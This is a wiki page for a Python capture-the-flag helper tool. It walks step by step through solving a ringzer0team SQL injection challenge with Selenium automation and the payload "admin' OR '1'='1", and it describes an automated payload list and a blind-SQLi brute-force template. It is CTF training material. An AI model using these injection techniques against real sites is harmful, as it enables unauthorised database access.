# Welcome to the CTFTool wiki!

First of all, call Tools.utils.get_usefull_functions() and have a look around.  
In Tools, you have multiple usefull tools like Tools.SQLiTool or Tools.XSSTool.  

# SQLiTool - SQL Injection:  
This is a step by step example using the first SQLi challenge on https://ringzer0team.com.  
The link to the challenge is: https://ringzer0team.com/challenges/1  

Before everything, make sure everything is installed and it can run without problem.


Step 1: Start the tool.  
By default, the tool is designed to be started with Burp as a proxy on 127.0.0.1:8080 and this github project as URL. In my case, I will start the tool without proxy: 

    python main.py --no-proxy -u https://ringzer0team.com/login


Step 2: Login.  
The login has been based on ringzer0team login page. You might need to give the tool some info on how to login automatically. In this case I use:  

    mainBrowserTool.login(form_control_index=2)  


Step 3: Access the challenge.  

    mainBrowserTool.browser.get("https://ringzer0team.com/challenges/1")  


Step 4: define a function to simplify the exploit.  
To do this, I look in the page to find the name of the element where I input the payload, how to click find and click the button (is there an ID?, do I go by class name?, etc.) and where is the result displayed.  

    def do_challenge_1(text):  
        mainBrowserTool.browser.find_element_by_name("username").send_keys(text)  
        mainBrowserTool.wait_for_page_load_after_element_click(mainBrowserTool.browser.find_elements_by_class_name('form-control')[2])  
        mainBrowserTool.remove_password_type()  
        print(mainBrowserTool.browser.find_element_by_class_name('alert').text)  
        if "GOOD JOB! FLAG" in mainBrowserTool.browser.find_element_by_class_name('alert').text:  
            return True #Used for automatic tests
        else:
            return False


Step 5: Exploit.

    do_challenge_1('admin')  
    do_challenge_1("admin' OR '1'='1")  


More possibilities:  
- Use automatic SQLi tests:  
It is also possible to automate the detection using the list of payloads in the SQLiTool: 
Tools.SQLiTool.try_default_SQLi_tests(do_challenge_1)  
You then need to manually interpret the result/output.  

- When you are in front of a blind SQLi, once you have the function that defines the logic, you can use the built-in brute force function (based on substr logic):  
def general_brute_force_substr(func, payload, letters="", lower=False, upper=False, number=False, punct=False)  
To use it, you need to give it a template of a payload to use, for example: "' and substr((select version()),1,[count])=[letters] --". Here, [count] and [letters] will be replaced by the bruteforce values.  



## More to come...